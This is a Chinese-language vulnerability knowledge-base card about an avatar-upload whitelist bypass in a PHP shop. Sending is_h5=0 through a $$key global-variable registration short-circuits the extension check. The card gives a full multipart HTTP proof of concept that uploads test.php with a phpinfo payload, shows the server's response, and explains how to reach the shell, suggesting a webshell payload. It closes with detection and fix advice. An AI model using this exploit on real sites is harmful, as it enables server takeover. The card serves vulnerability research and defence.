---
id: web-generic-file-upload-global-var-register-is-h5-extension-whitelist-bypass
title: PHP 商城头像上传白名单判断 in_array($ext,$allow_ext)==false && !isset($is_h5) 依赖未初始化变量：global.php 的 $$key 全局变量注册让 GET/POST 带 is_h5=0 即可短路扩展名白名单并跳过 is_h5==1 的 H5 base64 分支，分片合并按上传文件名后缀落盘 .php getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: php-global-variable-register-uninitialized-flag-upload-whitelist-bypass
tags:
- php
- file-upload
- variable-variables
- global-variable-registration
- uninitialized-variable
- whitelist-bypass
- avatar-upload
- chunked-upload
- getshell
- cms
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1481
  verified_at: '2026-12-21T17:11:12+08:00'
  notes: 已对照原文与关键截图核对：global.php 的 $$key 全局变量注册、$allow_ext 白名单、pathinfo 取上传后缀、in_array(...)==false && !isset($is_h5) 短路、isset($is_h5)&&$is_h5==1 的 H5 base64 分支（取 is_h5=0 跳过）、$filePath/$uploadPath 按上传后缀拼接、avatar 目录缩略图 _s 路径覆盖、uploadDir 白名单、分片合并逻辑与响应 JSON 均与原文/截图一致；已按抓包截图修正 PoC 与步骤中表单字段：filename 为空值、WU_FILE_10 属 id 字段；is_h5 仅为源码变量标识符；商城产品名与防护代码来源名称未入卡；无受影响版本、无 CVE；与既有同入口 $$key 卡为不同利用链
url: /docs/web/generic/file-upload/web-generic-file-upload-global-var-register-is-h5-extension-whitelist-bypass/
draft: false
kb_aliases:
- is_h5 绕过上传白名单
- $$key 全局变量注册造出 is_h5
- 未初始化变量 !isset 白名单短路
- in_array($ext,$allow_ext)==false && !isset($is_h5)
- 头像上传 is_h5=0 getshell
- upload_img.php 任意后缀上传
- H5 base64 分支跳过
- 分片上传合并 .php 落盘
- avatar _s 缩略图路径去掉 _s 还原
---

## 一句话结论

某 PHP 开源商城的前台用户中心头像上传接口 `inc/module/upload_img.php` 把扩展名白名单写成 `if(in_array($ext, $allow_ext)==false && !isset($is_h5))`，而 `$is_h5` 在该模块里从未初始化；入口 `inc/function/global.php` 又把 GET/POST 的每个参数按 `$$key = $value` 注册为同名全局变量。于是请求里带一个 `is_h5=0`（任意「已设置且 != 1」的值）即可：`!isset($is_h5)` 为假使白名单判断整条短路，`isset($is_h5) && $is_h5==1` 的 H5 base64 分支也不进入，程序落到普通分片上传流程，用 `pathinfo($_FILES['file']['name'])` 取到的攻击者后缀拼 `$uploadPath` 原样落盘——上传 `test.php` 即 getshell，响应 `data.img`/`data.thumb` 回显路径（`avatar` 目录下是带 `_s` 的缩略图路径，去掉 `_s` 就是原文件）。

## 原理

- **入口处全局变量注册（应用层 register_globals）**：`inc/function/global.php` 先做正则过滤（StopAttack 一类全局滤污），随后
  ```php
  if (!empty($_GET))  { foreach ($_GET  AS $key => $value) $$key = $value; }
  if (!empty($_POST)) { foreach ($_POST AS $key => $value) $$key = $value; }
  ```
  请求参数名直接成为全局变量名。`is_h5` 不是该模块从 `$_GET`/`$_POST` 显式读取的变量，但 `GET /upload_img.html?is_h5=0`（或 POST 字段 `is_h5=0`）会在进入模块前造出 `$is_h5 = '0'`。
- **白名单判断依赖未初始化变量，被 isset 短路**：
  ```php
  $allow_ext = array('gif','jpg','jpeg','bmp','png');
  $fileInfo = pathinfo($_FILES['file']['name']);
  $ext = strtolower($fileInfo["extension"]);                    // 扩展名，来自上传文件名
  if (in_array($ext, $allow_ext)==false && !isset($is_h5))      // 原文注释：并且 这里设置is_h5变量就好
  {
      $res['err'] = "图片格式仅支持 gif, jpg, jpeg, bmp, png."; die(json_encode_yec($res));
  }
  ```
  原意大概是 H5 上传不带 `file` 字段、用 `is_h5` 标记，所以「不是图片后缀且没走 H5」才拒绝。`&&` 左真右假则整体为假：只要 `$is_h5` 已被设置（isset 为真），`!isset($is_h5)` 为 false，`test.php` 的 `$ext='php'` 也直接放行。
- **同一个 `$is_h5` 还控制 H5 分支，取值不能等于 1**：
  ```php
  // h5上传 // is_h5=0.0
  if (isset($is_h5) && $is_h5==1) {
      require("./inc/class/pic.class.php");
      $img = $_POST['img'];
      $img = str_replace(' ', '+', trim($img));                 // post 的加号会被换成空格
      if (!empty($img)) {
          if (preg_match('/^(data:\s*image\/(\w+);base64,)/', $img)) {
              $file_name = $uploadPath . ".jpg";
              $base64_body = substr(strstr($img, ','), 1);
              $image = imagecreatefromstring(base64_decode($base64_body));
              imagejpeg($image, $file_name); imagedestroy($image);
              ...
              die(json_encode_yec($res));
          } else { $res['err'] = "图片内容不正确"; }
          die(json_encode_yec($res));
      }
      $res['err'] = "请选择图片"; die(json_encode_yec($res));
  }
  ```
  `is_h5` 弱比较（`==`）等于 1（`1`、`'1'`、`1.0` 等）会进入 base64 data URI 收图分支，内容经 `imagecreatefromstring` + `imagejpeg` 重编码并以 `die` 结束，走不到后面的普通上传；取 `0`（原文 `?is_h5=0`，代码注释 `//is_h5=0.0` 是同样思路）则「isset 为真、==1 为假」，两关都过。
- **随后是常规分片合并上传**（jQuery-File-Upload 风格的服务端逻辑，同一文件）：清理 `$targetDir` 中过期的 `.part`/`.parttmp` → `@fopen("{$filePath}_{$chunk}.parttmp","wb")` 并把 `$_FILES["file"]["tmp_name"]`（或 `php://input`）按 4096 字节块写入 → `rename("{$filePath}_{$chunk}.parttmp","{$filePath}_{$chunk}.part")` → 末块 `$done` 时 `@fopen($uploadPath,"wb")` + `flock(LOCK_EX)`，按 `$index=0..$chunks-1` 把各 `{$filePath}_{$index}.part` 依次 `fwrite` 进 `$uploadPath`，再 `unlink` 分片。
- **落盘文件名后缀完全跟着上传文件名**：
  ```php
  $filePath   = $targetDir . '/' . $fileName . '.' . $ext;
  $uploadPath = $uploadDir . '/' . $fileName . '.' . $ext;
  ```
  `$fileName` 由服务端生成（响应里是 32 位十六进制串），但 `$ext` 来自 `pathinfo($_FILES['file']['name'])` 且只做了 `strtolower`，可以写成 `php`，于是拼出可执行的 `upload/img/avatar/<日期>/<32位hex>.php`。
- **uploadDir 白名单**：`$con_type = array('comment','avatar','service','chat'); if (in_array($uploadDir, $con_type)==false) { $res['err']="上传目录不正确."; die(...); }`；表单字段 `uploadDir` 取其中任一（原文用 `avatar`）。
- **`avatar` 目录特有的缩略图路径覆盖（原文的坑）**：`if ($tmp_uploadDir == 'avatar') { $uploadPath = $smalltargetFile; }`，而
  ```php
  $img = new image();
  $smallfilename = $fileName . "_s" . '.' . $ext;               // 原文件名与扩展名之间插 _s
  $smalltargetFile = $uploadDir . '/' . $smallfilename;
  ```
  响应 `data.img`/`data.thumb` 于是都是 `..._s.php` 缩略图路径（如 `upload\img\avatar\20180125\<hex>_s.php`）。缩略图走 GD 处理（原文用 `jpg_payload.php` 生成的图片马多次未成功），但**原始上传文件** `<hex>.php` 是分片合并出来的原始内容，仍在同目录，把路径里的 `_s` 去掉即是 shell 地址。也可改传 `comment`/`service`/`chat` 目录避开这段覆盖。
- **为什么没被过滤拦下**：`global.php` 的正则过滤（StopAttack 对 `urldecode` 后的 GET/POST/COOKIE 值匹配 SQL 关键字和 `<script` 等）对 `is_h5=0`、`uploadDir=avatar`、`test.php`、`GIF89a...<?php phpinfo();?>` 都不命中；文件内容随 multipart 的 `$_FILES` 传递，不经过 `$_POST` 值检查。

## 触发条件

- PHP 应用把 GET/POST 参数用 `$$key`/`extract` 注册成全局变量（本场景在入口 `inc/function/global.php`），且注册发生在业务模块执行之前。
- 上传逻辑用「未初始化变量」作为白名单开关：如 `in_array($ext,$allow_ext)==false && !isset($var)`；同一变量还在后续 `isset($var) && $var==1` 之类分支里被弱比较。
- 白名单被跳过后到写文件之间，扩展名直接取自上传文件名（`pathinfo` 后无完整校验）。
- 接口允许前台普通注册用户访问（登录后进用户中心头像上传即可）。
- 上传目录在 Web 可访问路径下、可写且 `.php` 会被服务器解析。

## 利用步骤

1. 注册普通会员并登录，进入用户中心个人信息页，点「上传头像」。
2. 抓上传请求（`POST /upload_img.html`，multipart），在 URL 后加 `?is_h5=0`（或加 POST 字段 `is_h5=0`），只要值「已设置且不等于 1」。
3. 保持原表单字段：`uploadDir=avatar`、`is_thumb=1`、`filename`（空值）、`id=WU_FILE_10`、`name=<原文件名>`、`lastModifiedDate=...`、`size=...`；把 `file` 字段的 `filename` 改为 `test.php`（`Content-Type` 填 `image/jpeg` 即可），正文为 `GIF89a` + 任意填充 + `<?php phpinfo();?>`。
4. 发送后响应 `data.img` 是 `upload\img\avatar\<日期>\<32位hex>_s.php` 形态。
5. 浏览器访问 `/upload/img/avatar/<日期>/<32位hex>.php`（去掉 `_s`），页面执行 `phpinfo()`（原文截图确认）；把 payload 换成一句话或管理型 webshell 即可持续控制。

## PoC

```http
POST /upload_img.html?is_h5=0 HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary1fsyFcDPKcS4Gpsp
Cookie: PHPSESSID=<普通会员会话>

------WebKitFormBoundary1fsyFcDPKcS4Gpsp
Content-Disposition: form-data; name="uploadDir"

avatar
------WebKitFormBoundary1fsyFcDPKcS4Gpsp
Content-Disposition: form-data; name="is_thumb"

1
------WebKitFormBoundary1fsyFcDPKcS4Gpsp
Content-Disposition: form-data; name="filename"


------WebKitFormBoundary1fsyFcDPKcS4Gpsp
Content-Disposition: form-data; name="id"

WU_FILE_10
------WebKitFormBoundary1fsyFcDPKcS4Gpsp
Content-Disposition: form-data; name="name"

test.png
------WebKitFormBoundary1fsyFcDPKcS4Gpsp
Content-Disposition: form-data; name="lastModifiedDate"

Thu Jan 25 2018 16:39:44 GMT+0800
------WebKitFormBoundary1fsyFcDPKcS4Gpsp
Content-Disposition: form-data; name="size"

12
------WebKitFormBoundary1fsyFcDPKcS4Gpsp
Content-Disposition: form-data; name="file"; filename="test.php"
Content-Type: image/jpeg

GIF89a
<?php phpinfo();?>
------WebKitFormBoundary1fsyFcDPKcS4Gpsp--
```

响应（原文）：

```json
{"err":"","res":"","data":{"img":"upload\\img\\avatar\\20180125\\8913a2a8b57c78834f1ba927cd71ef0c_s.php","thumb":"upload\\img\\avatar\\20180125\\8913a2a8b57c78834f1ba927cd71ef0c_s.php"}}
```

去掉 `_s` 访问 `GET /upload/img/avatar/20180125/8913a2a8b57c78834f1ba927cd71ef0c.php` → 返回 phpinfo 页面。

## 变体与关联

- 同入口（同一 `$$key` 全局注册）的另一条线：[[web-php-waf-whitelist-get-p-admin-post-unfiltered-variable-overwrite]]——`$_GET['p']!='admin'` 才过滤 POST、`p=admin` 可使 POST 整段不过滤；本卡只借用该入口「参数名→全局变量」的注册能力，不依赖 WAF 白名单。
- 同家族「`$$key` 注册未初始化变量」：[[web-generic-file-upload-ueditor-action-upload-config-variable-register-overwrite]]（`CONFIG[fileAllowFiles][]` 改写 UEditor 上传白名单）、[[web-php-rce-ecommerce-cms-config-load-order-var-overwrite-news-eval-escape]]（覆盖 `$ym_allsort` 等配置变量进 eval）。
- 变体：`is_h5` 放 GET query 或 POST 字段均可；取值只要「isset 且 != 1」（`0`、`0.0`、`2`、非数字串在常见 PHP 版本下都不等于 1）；目录可换 `comment`/`service`/`chat` 避开 `avatar` 的 `_s` 覆盖；同模式可套到任何「`!isset($flag)` 才拦截 / `isset($flag)&&$flag==1` 才走特殊分支」的未初始化开关变量。
- 边界：应用不做 `$$key`/`extract` 注册或对注册键名做了限制时不成立；`is_h5` 取到弱等于 1 的值会落进 H5 分支被 `die` 掉；Web 服务器禁止上传目录执行 `.php`、或服务端强制重命名+固定扩展名时失效。

## 检测与防御

- 修复：删除 `$$key = $value` 式全局注册，改为按白名单显式取参；`$is_h5` 等开关在模块入口显式初始化（如 `$is_h5 = 0;`）并只在明确来源赋值；白名单判断不要用 `!isset($未初始化变量)` 当「默认放行」开关，应 `in_array($ext,$allow_ext,true)` 失败即拒绝；H5 分支用 `=== 1` 严格比较。
- 修复：上传最终文件名与扩展名由服务端生成/映射（固定图片后缀），不要拼 `pathinfo($_FILES['file']['name'])` 的后缀；上传目录禁脚本执行。
- 检测：上传接口请求出现 `is_h5`、`uploadDir`、`is_thumb` 等插件字段且 `filename` 为非图片后缀（`.php` 等）；`upload/img/avatar/<date>/` 出现 `.php` 文件或 `_s.php`；响应 `data.img` 为非图片后缀。
- 审计线索：全局搜 `$$key` / `$$k =` / `extract(`，再找用未初始化 `$flag` 做 `isset()` 的判断。
